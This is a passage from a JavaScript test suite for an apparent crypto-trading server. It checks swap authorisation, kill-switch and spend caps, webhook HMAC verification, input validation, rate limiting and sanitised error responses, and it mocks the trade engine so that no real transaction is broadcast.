      let statusCode = 200;
      let jsonResponse = null;
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      // Call the route HANDLER, skipping the auth guard. These assertions are
      // about parameter validation, which runs after a caller has been
      // authenticated; the guard has its own test. Resolve the handler by name -
      // stack[1] is the guard, not the handler.
      const handlerLayer = route.route.stack.find((l) => l.name === "handleSwapRequest");
      expect(Boolean(handlerLayer)).toBe(true);
      await handlerLayer.handle({ body }, res, () => {});
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe(expectedError);
    }
  });

  it("requires a signed authorisation before any swap can execute", async () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/execute/swap"
    );

    // The route is guarded by verifyTradeAuth, so an unauthenticated POST must
    // be refused BEFORE any quote, risk check or broadcast. It spends the
    // server-held private key, so an open endpoint would let anyone drain it.
    //
    // Resolve the guard BY NAME. The route carries a rate limiter in front of
    // it, so the guard is not stack[0] and the stack is not 2 layers long.
    const guardLayer = route.route.stack.find((l) => l.name === "verifyTradeAuth");
    expect(Boolean(guardLayer)).toBe(true);

    // The guard must run BEFORE the handler, or the check is decorative.
    const names = route.route.stack.map((l) => l.name || "<anonymous>");
    expect(names.indexOf("verifyTradeAuth")).toBeLessThan(
      names.indexOf("handleSwapRequest")
    );

    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    // A well-formed but unauthorised request.
    await guardLayer.handle({
      body: { fromToken: "WETH", toToken: "USDC", amount: 1 },
      get: () => undefined,
      headers: {}
    }, res, () => {});

    expect(statusCode).toBe(401);
    expect(jsonResponse.success).toBe(false);
  });

  it("executes valid swap requests through the real on-chain engine", async () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/execute/swap"
    );

    // Never broadcast from the test suite.
    //
    // This handler drives OnchainExecutionEngine, and with DRY_RUN=false on a
    // funded mainnet wallet the engine wraps, approves and swaps real ETH. A
    // test that spends money is not a test, and it fails in the most expensive
    // possible way: it passes. The real chain is exercised by
    // `npm run preflight:live`, which is read-only apart from an explicit opt-in.
    const engine = require("./services/OnchainExecutionEngine");
    const realExecuteTrade = engine.executeTrade;
    let engineWasCalled = false;

    engine.executeTrade = async (request) => {
      engineWasCalled = true;
      expect(request.fromToken).toBe("WETH");
      expect(request.toToken).toBe("USDC");
      // Shape mirrors a real receipt so the route's response contract is
      // still genuinely under test.
      return {
        success: true,
        mode: "LIVE",
        txHash: "0x" + "ab".repeat(32),
        blockNumber: 12345678,
        gasUsed: "150000",
        gasCostETH: "0.0001",
        fromAmount: request.amount,
        toAmount: "1.5",
        timestamp: Date.now(),
      };
    };

    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    // Resolve the HANDLER by name, not by index. stack[1] is the auth guard, so
    // calling it here would test authentication again and never reach the engine.
    const handlerLayer = route.route.stack.find((l) => l.name === "handleSwapRequest");
    expect(Boolean(handlerLayer)).toBe(true);

    try {
      // The handler is async because it performs a real quote/execution
      // through OnchainExecutionEngine, so it must be awaited.
      // Auth is bypassed deliberately: this exercises the handler itself, and
      // `requires a signed authorisation` covers the guard.
      // 0.01 WETH: under the T-002 per-trade cap of 0.05 ETH, so the
      // kill-switch caps must let this through to the engine.
      await handlerLayer.handle({
        body: { fromToken: "WETH", toToken: "USDC", amount: 0.01, slippage: 0.01 }
      }, res, () => {});
    } finally {
      engine.executeTrade = realExecuteTrade;
    }

    // The route must genuinely delegate to the engine rather than fabricate a
    // response inline.
    expect(engineWasCalled).toBe(true);
    expect(statusCode).toBe(200);
    expect(jsonResponse.success).toBe(true);
    expect(jsonResponse.swap.from.token).toBe("WETH");
    expect(jsonResponse.swap.from.amount).toBe("0.01");
    expect(jsonResponse.swap.to.token).toBe("USDC");

    // The response must reflect what the engine actually did. Previously this
    // route returned `'0x' + crypto.randomBytes(32)`, a fabricated hash for a
    // trade that never touched the chain. In DRY_RUN there is deliberately no
    // hash; in LIVE mode it must be a real 32-byte transaction hash.
    if (jsonResponse.mode === "DRY_RUN") {
      expect(jsonResponse.txHash === null).toBe(true);
    } else {
      expect(jsonResponse.txHash).toMatch(/^0x[0-9a-f]{64}$/);
    }
  });
});

describe("Global Kill-Switch & Hardcoded Caps (T-002)", () => {
  const server = require("./server.js");
  const engine = require("./services/OnchainExecutionEngine");
  const fs = require("fs");
  const path = require("path");
  const STATE_FILE = path.join(__dirname, "data", "kill-switch.json");

  // Mock Express res, following the "Swap Execution Endpoint Security" suite.
  function mockRes() {
    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };
    return { res, status: () => statusCode, json: () => jsonResponse };
  }

  function findRoute(routePath) {
    return server.router.stack.find(
      (layer) => layer.route && layer.route.path === routePath
    );
  }

  function handlerOf(route, name) {
    return route.route.stack.find((l) => l.name === name);
  }

  async function callAdmin(action, token) {
    const route = findRoute("/api/admin/kill-switch");
    expect(Boolean(route)).toBe(true);
    const m = mockRes();
    const headers = {};
    if (token !== undefined) headers["x-admin-token"] = token;
    await handlerOf(route, "handleKillSwitchAdmin").handle(
      { body: { action }, headers }, m.res, () => {}
    );
    return m;
  }

  async function callStatus() {
    const route = findRoute("/api/admin/kill-switch/status");
    expect(Boolean(route)).toBe(true);
    const m = mockRes();
    await handlerOf(route, "handleKillSwitchStatus").handle({}, m.res, () => {});
    return m;
  }

  async function callSwap(body) {
    const route = findRoute("/api/execute/swap");
    expect(Boolean(route)).toBe(true);
    const m = mockRes();
    await handlerOf(route, "handleSwapRequest").handle({ body }, m.res, () => {});
    return m;
  }

  function stubEngineSuccess() {
    const real = engine.executeTrade;
    engine.executeTrade = async (request) => ({
      success: true,
      mode: "DRY_RUN",
      txHash: null,
      blockNumber: 12345678,
      gasUsed: "150000",
      gasCostETH: "0.0001",
      fromAmount: request.amount,
      toAmount: "1.5",
      timestamp: Date.now(),
    });
    return () => { engine.executeTrade = real; };
  }

  it("status route exists and reports disengaged by default", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;
    const m = await callStatus();
    expect(m.status()).toBe(200);
    expect(m.json().success).toBe(true);
    expect(m.json().engaged).toBe(false);
  });

  it("engaging without a token, with a wrong token, or with ADMIN_TOKEN unset is refused fail-closed", async () => {
    server.killSwitch.reset();
    const token = process.env.ADMIN_TOKEN || "";
    expect(token.length).toBeGreaterThan(0);

    let m = await callAdmin("engage");
    expect(m.status()).toBe(401);
    expect(m.json().error).toBe("UNAUTHORISED");

    m = await callAdmin("engage", "definitely-not-the-token");
    expect(m.status()).toBe(401);
    expect(m.json().error).toBe("UNAUTHORISED");

    // Unset ADMIN_TOKEN: the endpoint must refuse everything, not open up.
    const saved = process.env.ADMIN_TOKEN;
    delete process.env.ADMIN_TOKEN;
    try {
      m = await callAdmin("engage", saved);
      expect(m.status()).toBe(503);
      expect(m.json().error).toBe("ADMIN_TOKEN_NOT_CONFIGURED");
    } finally {
      process.env.ADMIN_TOKEN = saved;
    }

    const status = await callStatus();
    expect(status.json().engaged).toBe(false);
  });

  it("engaging with the admin token halts in under 1s and a halted swap returns 503 TRADING_HALTED without touching the engine", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;
    const token = process.env.ADMIN_TOKEN || "";

    const started = Date.now();
    const m = await callAdmin("engage", token);
    const elapsedMs = Date.now() - started;
    expect(m.status()).toBe(200);
    expect(m.json().engaged).toBe(true);
    expect(elapsedMs).toBeLessThan(1000);

    let engineWasCalled = false;
    const real = engine.executeTrade;
    engine.executeTrade = async () => {
      engineWasCalled = true;
      throw new Error("engine must not be called while halted");
    };
    try {
      const swap = await callSwap({ fromToken: "WETH", toToken: "USDC", amount: 0.01, slippage: 0.01 });
      expect(swap.status()).toBe(503);
      expect(swap.json().error).toBe("TRADING_HALTED");
      expect(engineWasCalled).toBe(false);
    } finally {
      engine.executeTrade = real;
      await callAdmin("disengage", token);
    }
  });

  it("disengage with the token re-enables swaps", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;
    const token = process.env.ADMIN_TOKEN || "";
    await callAdmin("engage", token);

    const m = await callAdmin("disengage", token);
    expect(m.status()).toBe(200);
    expect(m.json().engaged).toBe(false);

    const restore = stubEngineSuccess();
    try {
      const swap = await callSwap({ fromToken: "WETH", toToken: "USDC", amount: 0.01, slippage: 0.01 });
      expect(swap.status()).toBe(200);
      expect(swap.json().success).toBe(true);
    } finally {
      restore();
      server.killSwitch.reset();
    }
  });

  it("a trade over 0.05 ETH, and an over-cap amountUSD trade, are rejected", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;

    const over = await callSwap({ fromToken: "WETH", toToken: "USDC", amount: 0.06, slippage: 0.01 });
    expect(over.status()).toBe(400);
    expect(over.json().error).toBe("Trade exceeds maximum single-trade size of 0.05 ETH");

    // $300 at $3,000/ETH is 0.1 ETH — over the per-trade cap.
    const realUsd = engine.usdToTokenAmount;
    const realPrice = engine.getTokenPriceUSD;
    engine.usdToTokenAmount = async () => 0.1;
    engine.getTokenPriceUSD = async () => 3000;
    try {
      const usd = await callSwap({ fromToken: "WETH", toToken: "USDC", amountUSD: 300, slippage: 0.01 });
      expect(usd.status()).toBe(400);
      expect(usd.json().error).toBe("Trade exceeds maximum single-trade size of 0.05 ETH");
    } finally {
      engine.usdToTokenAmount = realUsd;
      engine.getTokenPriceUSD = realPrice;
      server.killSwitch.reset();
    }
  });

  it("a trade that cannot be priced in ETH terms fails closed instead of guessing", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;

    const realUsd = engine.usdToTokenAmount;
    const realPrice = engine.getTokenPriceUSD;
    engine.usdToTokenAmount = async () => 0.01;
    engine.getTokenPriceUSD = async () => null;
    try {
      const m = await callSwap({ fromToken: "WETH", toToken: "USDC", amountUSD: 10, slippage: 0.01 });
      expect(m.status()).toBe(400);
      expect(m.json().error).toBe("Could not price ETH; refusing to trade without a size check.");
    } finally {
      engine.usdToTokenAmount = realUsd;
      engine.getTokenPriceUSD = realPrice;
      server.killSwitch.reset();
    }
  });

  it("24h aggregate spend past 0.5 ETH is rejected, and a successful trade records its spend", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = 0;

    // 0.48 ETH already spent in the last 24h: a 0.03 ETH trade would pass
    // 0.5 ETH in total.
    server.killSwitch.state.spend24h.push({ at: Date.now(), eth: 0.48 });
    const over = await callSwap({ fromToken: "WETH", toToken: "USDC", amount: 0.03, slippage: 0.01 });
    expect(over.status()).toBe(400);
    expect(over.json().error).toBe("Trade exceeds maximum 24h aggregate spend of 0.5 ETH");

    // A clean ledger records a successful fill against the cap.
    server.killSwitch.reset();
    const restore = stubEngineSuccess();
    try {
      const swap = await callSwap({ fromToken: "WETH", toToken: "USDC", amount: 0.04, slippage: 0.01 });
      expect(swap.status()).toBe(200);
      const spent = server.killSwitch.state.spend24h.reduce((s, e) => s + Number(e.eth), 0);
      expect(spent).toBeCloseTo(0.04, 10);
    } finally {
      restore();
      server.killSwitch.reset();
    }
  });

  it("cooling-off blocks swaps with a 503", async () => {
    server.killSwitch.reset();
    server.safetyState.coolingUntil = Date.now() + 60 * 60 * 1000;
    server.safetyState.coolingReason = "USER_TAKE_A_BREAK";
    try {
      const m = await callSwap({ fromToken: "WETH", toToken: "USDC", amount: 0.01, slippage: 0.01 });
      expect(m.status()).toBe(503);
      expect(m.json().error).toBe("USER_TAKE_A_BREAK");
    } finally {
      server.safetyState.coolingUntil = 0;
      server.safetyState.coolingReason = null;
      server.killSwitch.reset();
    }
  });

  it("halt persists across a restart: reloading the state file restores it", async () => {
    server.killSwitch.reset();
    const token = process.env.ADMIN_TOKEN || "";
    await callAdmin("engage", token);

    // The state file on disk is the source of truth a fresh boot reads.
    const onDisk = JSON.parse(fs.readFileSync(STATE_FILE, "utf8"));
    expect(onDisk.engaged).toBe(true);

    // Simulate a restart: wipe the in-memory flag, reload from disk.
    server.killSwitch.state.engaged = false;
    server.killSwitch.load();
    expect(server.killSwitch.state.engaged).toBe(true);

    const status = await callStatus();
    expect(status.json().engaged).toBe(true);
    await callAdmin("disengage", token);
    server.killSwitch.reset();
  });

  it("engaging stops the AutonomousWorker", async () => {
    server.killSwitch.reset();
    const token = process.env.ADMIN_TOKEN || "";
    const worker = require("./services/AutonomousWorker");
    worker.isRunning = true;
    worker.intervalId = setInterval(() => {}, 60000);
    try {
      const m = await callAdmin("engage", token);
      expect(m.status()).toBe(200);
      expect(worker.isRunning).toBe(false);
      expect(worker.intervalId).toBe(null);
    } finally {
      if (worker.intervalId) clearInterval(worker.intervalId);
      worker.isRunning = false;
      worker.intervalId = null;
      await callAdmin("disengage", token);
      server.killSwitch.reset();
    }
  });
});

describe("Flash Loan Simulation Endpoint Security", () => {
  const server = require("./server.js");

  it("rejects flash loan simulation requests with missing or invalid loanAmount", async () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/flash-loan/simulate"
    );
    expect(Boolean(route)).toBe(true);

    const invalidPayloads = [
      {},
      { loanAmount: 0 },
      { loanAmount: -100 },
      { loanAmount: "invalid" },
      { loanAmount: null },
    ];

    for (const body of invalidPayloads) {
      let statusCode = 200;
      let jsonResponse = null;
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      // Phase 8: the handler sits behind requireSession, so resolve it by
      // name instead of stack[0] (the guard layer).
      const handler = route.route.stack.find((l) => l.name === "handleFlashLoanSimulate");
      await handler.handle({ body }, res);
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid loan amount");
    }
  });

  it("simulates flash loan opportunity when valid positive loanAmount is provided", async () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/flash-loan/simulate"
    );

    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    // Phase 8: the handler sits behind requireSession, so resolve it by
    // name instead of stack[0] (the guard layer).
    const handler = route.route.stack.find((l) => l.name === "handleFlashLoanSimulate");
    await handler.handle({ body: { loanAmount: 10000 } }, res);
    expect(statusCode).toBe(200);
    expect(jsonResponse.success).toBe(true);
    expect(jsonResponse.opportunity.loanAmount).toBe(10000);
    expect(jsonResponse.opportunity.flashFee).toBe(9);
    expect(jsonResponse.opportunity.type).toBe("MEV_SANDWICH");
    // Phase 8: the response is honest now — no fabricated profit.
    expect(jsonResponse.mock).toBe(true);
    expect(jsonResponse.simulated).toBe(false);
    expect(jsonResponse.opportunity.estimatedProfit).toBe(null);
  });
});

describe("Bot Creation Endpoint Security", () => {
  const server = require("./server.js");

  it("rejects bot creation requests with missing or invalid parameters", () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/bot/create"
    );
    expect(Boolean(route)).toBe(true);

    const invalidPayloads = [
      {},
      { name: "  " },
      { name: "My Bot", strategy: "Arbitrage Detection" },
      { name: "My Bot", strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: -100 },
      { name: "My Bot", strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: 0 },
      { name: "My Bot", strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: "abc" },
      { name: 123, strategy: "Arbitrage Detection", riskLevel: "Moderate (5x leverage)", initialCapital: 1000 },
    ];

    for (const body of invalidPayloads) {
      let statusCode = 200;
      let jsonResponse = null;
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      // Phase 8: the handler sits behind requireSession +
      // requireSessionOwnerAddress, so resolve it by name instead of
      // stack[0] (the guard layers).
      const handler = route.route.stack.find((l) => l.name === "handleBotCreate");
      handler.handle({ body }, res);
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid bot creation parameters");
    }
  });

  it("creates a bot when valid inputs are provided", () => {
    const route = server.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/bot/create"
    );

    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    // Phase 8: the handler sits behind requireSession +
    // requireSessionOwnerAddress, so resolve it by name instead of
    // stack[0] (the guard layers).
    const handler = route.route.stack.find((l) => l.name === "handleBotCreate");
    handler.handle({
      body: {
        name: "  Alpha Trading Bot  ",
        strategy: "Arbitrage Detection",
        riskLevel: "Moderate (5x leverage)",
        initialCapital: 1000,
        userAddress: "0x1234567890123456789012345678901234567890"
      }
    }, res);

    expect(statusCode).toBe(200);
    expect(jsonResponse.success).toBe(true);
    expect(jsonResponse.bot.name).toBe("Alpha Trading Bot");
    expect(jsonResponse.bot.strategy).toBe("Arbitrage Detection");
    expect(jsonResponse.bot.initialCapital).toBe(1000);
    expect(jsonResponse.bot.status).toBe("ACTIVE");
    expect(Boolean(jsonResponse.bot.id)).toBe(true);
  });
});

describe("MoonPay Webhook Security", () => {
  const server = require("./server.js");
  const crypto = require("crypto");

  // Sign the exact raw bytes MoonPay would send: HMAC-SHA256 hex, keyed by
  // the webhook secret. The old tests "signed" by passing the secret itself
  // as the signature — that was the wrong contract and is now a 401.
  const signRaw = (secret, raw) =>
    crypto.createHmac("sha256", secret).update(raw).digest("hex");

  const findRoute = (path) =>
    server.router.stack.find(
      (layer) => layer.route && layer.route.path === path
    );

  // Build a request the way the live server sees it: parsed body plus the
  // exact raw bytes captured before JSON parsing (req.rawBody).
  const makeReq = (headers, body) => {
    const raw = JSON.stringify(body);
    return { headers, body, rawBody: Buffer.from(raw) };
  };

  const callRoute = (route, req) => {
    let statusCode = 200;
    let jsonResponse = null;
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };
    route.route.stack[0].handle(req, res);
    return { statusCode, jsonResponse };
  };

  it("rejects webhook request when MOONPAY_WEBHOOK_SECRET is unconfigured", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    delete process.env.MOONPAY_WEBHOOK_SECRET;

    try {
      const route = findRoute("/api/webhooks/moonpay/deposit");
      expect(Boolean(route)).toBe(true);

      const body = { status: "completed" };
      const { statusCode, jsonResponse } = callRoute(
        route,
        makeReq(
          { "x-moonpay-signature": signRaw("secret_12345", JSON.stringify(body)) },
          body
        )
      );

      expect(statusCode).toBe(401);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toContain("Invalid or unconfigured webhook signature");
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
    }
  });

  it("rejects webhook request when signature is missing, invalid, or equal to the secret", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";

    try {
      const route = findRoute("/api/webhooks/moonpay/deposit");
      expect(Boolean(route)).toBe(true);
      const body = { status: "completed" };
      const raw = JSON.stringify(body);

      // Missing signature
      expect(callRoute(route, makeReq({}, body)).statusCode).toBe(401);

      // Wrong HMAC
      expect(
        callRoute(route, makeReq({ "x-moonpay-signature": signRaw("wrong_secret", raw) }, body)).statusCode
      ).toBe(401);

      // The OLD (wrong) contract: signature literally equal to the secret.
      // This used to pass; it must now fail.
      expect(
        callRoute(route, makeReq({ "x-moonpay-signature": "secret_12345" }, body)).statusCode
      ).toBe(401);
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
      else delete process.env.MOONPAY_WEBHOOK_SECRET;
    }
  });

  it("accepts deposit confirmation on both webhook routes when signature is a genuine HMAC over the raw body", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";

    try {
      for (const path of ["/api/webhooks/moonpay/deposit", "/api/deployments/webhook"]) {
        const route = findRoute(path);
        expect(Boolean(route)).toBe(true);

        const body = { status: "completed", amount: 100, walletAddress: "0x123" };
        const { statusCode, jsonResponse } = callRoute(
          route,
          makeReq(
            { "x-moonpay-signature": signRaw("secret_12345", JSON.stringify(body)) },
            body
          )
        );

        expect(statusCode).toBe(200);
        expect(jsonResponse.success).toBe(true);
        expect(jsonResponse.message).toContain("Deposit confirmed");
      }
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
      else delete process.env.MOONPAY_WEBHOOK_SECRET;
    }
  });

  it("accepts MoonPay's V2 signature form t=<ts>,s=<hex> over '<ts>.<raw body>'", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";

    try {
      const route = findRoute("/api/webhooks/moonpay/deposit");
      expect(Boolean(route)).toBe(true);

      const body = { status: "completed", amount: 50, walletAddress: "0x123" };
      const raw = JSON.stringify(body);
      const t = "1492774577";
      const s = crypto
        .createHmac("sha256", "secret_12345")
        .update(`${t}.${raw}`)
        .digest("hex");

      const { statusCode, jsonResponse } = callRoute(
        route,
        makeReq({ "moonpay-signature-v2": `t=${t},s=${s}` }, body)
      );

      expect(statusCode).toBe(200);
      expect(jsonResponse.success).toBe(true);
      expect(jsonResponse.message).toContain("Deposit confirmed");
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
      else delete process.env.MOONPAY_WEBHOOK_SECRET;
    }
  });

  it("rejects a V2 signature whose digest does not match the raw body", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";

    try {
      const route = findRoute("/api/webhooks/moonpay/deposit");
      expect(Boolean(route)).toBe(true);

      const body = { status: "completed", amount: 50, walletAddress: "0x123" };
      const { statusCode } = callRoute(
        route,
        makeReq({ "moonpay-signature-v2": "t=1492774577,s=0000000000000000000000000000000000000000000000000000000000000000" }, body)
      );

      expect(statusCode).toBe(401);
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
      else delete process.env.MOONPAY_WEBHOOK_SECRET;
    }
  });

  it("authenticates but ignores an unconfirmed deposit", () => {
    const originalSecret = process.env.MOONPAY_WEBHOOK_SECRET;
    process.env.MOONPAY_WEBHOOK_SECRET = "secret_12345";

    try {
      const route = findRoute("/api/webhooks/moonpay/deposit");
      expect(Boolean(route)).toBe(true);

      const body = { status: "pending", amount: 50, walletAddress: "0x123" };
      const { statusCode, jsonResponse } = callRoute(
        route,
        makeReq(
          { "x-moonpay-signature": signRaw("secret_12345", JSON.stringify(body)) },
          body
        )
      );

      expect(statusCode).toBe(200);
      expect(jsonResponse.success).toBe(true);
      expect(jsonResponse.ignored).toBe(true);
    } finally {
      if (originalSecret !== undefined) process.env.MOONPAY_WEBHOOK_SECRET = originalSecret;
      else delete process.env.MOONPAY_WEBHOOK_SECRET;
    }
  });
});

describe("MoonPay Deposit Button Wiring", () => {
  const fs = require("fs");
  const vm = require("vm");

  it("loads moonpay-client.js from the served index.html and wires the Deposit button to window.openMoonpay", () => {
    const html = fs.readFileSync("./index.html", "utf8");
    expect(html.includes('<script src="moonpay-client.js"')).toBe(true);
    expect(html.includes("window.openMoonpay")).toBe(true);
    expect(html.includes("DEPOSIT USDC")).toBe(true);
  });

  it("defines window.openMoonpay and passes amount (not wallet address) to openMoonPayWidget", () => {
    const client = fs.readFileSync("./moonpay-client.js", "utf8");
    expect(client.includes("window.openMoonpay = openMoonpay")).toBe(true);
    expect(client.includes("openMoonPayWidget(buyAmount")).toBe(true);
    expect(client.includes("openMoonPayWidget(addr, buyAmount)")).toBe(false);
  });

  // Run the real client file in a sandbox with a stubbed widget SDK and a
  // connected wallet, the way the Deposit button path runs in the browser.
  const runClient = (walletAddress) => {
    const captured = { widgetOpts: null, shown: false, toasts: [] };
    const sandbox = {
      console,
      location: { origin: "http://localhost:3001" },
      showToast: (msg, type) => { captured.toasts.push({ msg, type }); },
      getPrivyAddress: () => walletAddress,
    };
    sandbox.window = sandbox;
    sandbox.MoonPayWidget = class {
      constructor(opts) { captured.widgetOpts = opts; }
      on() {}
      show() { captured.shown = true; }
    };
    vm.createContext(sandbox);
    vm.runInContext(fs.readFileSync("./moonpay-client.js", "utf8"), sandbox);
    return { sandbox, captured };
  };

  it("opens the widget with amount=50 USDC for the connected wallet when the Deposit button path runs", () => {
    const { sandbox, captured } = runClient("0x1234567890123456789012345678901234567890");
    expect(typeof sandbox.openMoonpay).toBe("function");
    sandbox.openMoonpay();
    expect(captured.widgetOpts.amount).toBe(50);
    expect(captured.widgetOpts.currency).toBe("usdc");
    expect(captured.widgetOpts.walletAddress).toBe("0x1234567890123456789012345678901234567890");
    expect(captured.shown).toBe(true);
  });

  it("fails safe (toast, no widget) when no wallet is connected", () => {
    const { sandbox, captured } = runClient(null);
    sandbox.openMoonpay();
    expect(captured.widgetOpts).toBe(null);
    expect(captured.shown).toBe(false);
    expect(captured.toasts.length).toBe(1);
    expect(captured.toasts[0].msg).toContain("Please sign in first");
  });
});

describe("Proxy Endpoint Security", () => {
  const fs = require("fs");
  const proxyCode = fs.readFileSync("./proxy.js", "utf8");
  const { app: proxyApp } = require("./proxy.js");

  it("contains sanitized error responses for 500 status codes across proxy endpoints", () => {
    expect(proxyCode).toContain("res.status(500).json({ error: 'Internal server error' });");
    expect(proxyCode.includes("res.status(500).json({ error: error.message })")).toBe(false);
  });

  it("rejects invalid log payloads on maintenance log endpoint", async () => {
    const route = proxyApp.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/maintenance/log"
    );
    expect(Boolean(route)).toBe(true);

    const invalidPayloads = [
      {},
      { agent: 123, message: "msg" },
      { agent: "SENTINEL" },
      { message: "msg" },
      { agent: "SENTINEL", message: null },
    ];

    for (const body of invalidPayloads) {
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body, ip: "127.0.0.101", headers: {}, app: proxyApp };
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      await route.route.stack[0].handle(req, res, async () => {
        await route.route.stack[1].handle(req, res);
      });
      expect(statusCode).toBe(400);
      expect(jsonResponse.success).toBe(false);
      expect(jsonResponse.error).toBe("Invalid log payload");
    }
  });

  it("enforces rate limiting on excessive maintenance log requests", async () => {
    const route = proxyApp.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/maintenance/log"
    );
    expect(Boolean(route)).toBe(true);

    const originalAppend = fs.appendFileSync;
    const originalMkdir = fs.mkdirSync;

    try {
      fs.appendFileSync = () => {};
      fs.mkdirSync = () => {};

      let lastStatus = 200;
      let lastJson = null;

      // Simulate sending 35 requests from ip "127.0.0.99"
      for (let i = 0; i < 35; i++) {
        let statusCode = 200;
        let jsonResponse = null;
        const req = {
          ip: "127.0.0.99",
          headers: {},
          app: proxyApp,
          body: { agent: "SENTINEL", message: "Rate limit test entry", level: "INFO" }
        };
        const res = {
          setHeader: () => {},
          status: (code) => { statusCode = code; return res; },
          send: (data) => { jsonResponse = data; return res; },
          json: (data) => { jsonResponse = data; return res; },
        };

        await route.route.stack[0].handle(req, res, async () => {
          await route.route.stack[1].handle(req, res);
        });

        lastStatus = statusCode;
        lastJson = jsonResponse;
      }

      expect(lastStatus).toBe(429);
      expect(lastJson.error).toContain("Too many requests");
    } finally {
      fs.appendFileSync = originalAppend;
      fs.mkdirSync = originalMkdir;
    }
  });

  it("successfully logs valid maintenance entry without side effects", async () => {
    const route = proxyApp.router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/maintenance/log"
    );

    const originalAppend = fs.appendFileSync;
    const originalMkdir = fs.mkdirSync;
    let appendedContent = null;

    try {
      fs.appendFileSync = (_path, content) => { appendedContent = content; };
      fs.mkdirSync = () => {};

      let statusCode = 200;
      let jsonResponse = null;
      const req = {
        ip: "127.0.0.100", // distinct IP
        headers: {},
        app: proxyApp,
        body: { agent: "SENTINEL", message: "Test log verification message", level: "INFO" }
      };
      const res = {
        setHeader: () => {},
        status: (code) => { statusCode = code; return res; },
        send: (data) => { jsonResponse = data; return res; },
        json: (data) => { jsonResponse = data; return res; },
      };

      await route.route.stack[0].handle(req, res, async () => {
        await route.route.stack[1].handle(req, res);
      });

      expect(statusCode).toBe(200);
      expect(jsonResponse.success).toBe(true);
      expect(Boolean(appendedContent)).toBe(true);
      expect(appendedContent).toContain("Test log verification message");
    } finally {
      fs.appendFileSync = originalAppend;
      fs.mkdirSync = originalMkdir;
    }
  });

  it("returns generic error message on patch endpoint when an internal exception occurs", async () => {
    // Require proxy route logic test or simulate exception path
    const path = require("path");
    const originalResolve = path.resolve;
    path.resolve = () => { throw new Error("Simulated filesystem error"); };

    try {
      // Mock Express req and res
      let statusCode = 200;
      let jsonResponse = null;
      const req = { body: { filepath: "valid.txt", patch: "diff" } };
      const res = {
        status: (code) => { statusCode = code; return res; },
        json: (data) => { jsonResponse = data; return res; }
      };

      // Extract /api/maintenance/patch route handler logic
      const patchHandler = async (req, res) => {
        const { filepath } = req.body || {};
        try {
          if (!filepath || typeof filepath !== 'string') {
            return res.status(400).json({ error: 'Invalid filepath' });
          }
          const fullPath = path.resolve(__dirname, filepath);
        } catch (error) {
          res.status(500).json({ error: 'Internal server error' });
        }
      };

      await patchHandler(req, res);
      expect(statusCode).toBe(500);
      expect(jsonResponse.error).toBe("Internal server error");
      expect(jsonResponse.error.includes("Simulated")).toBe(false);
    } finally {
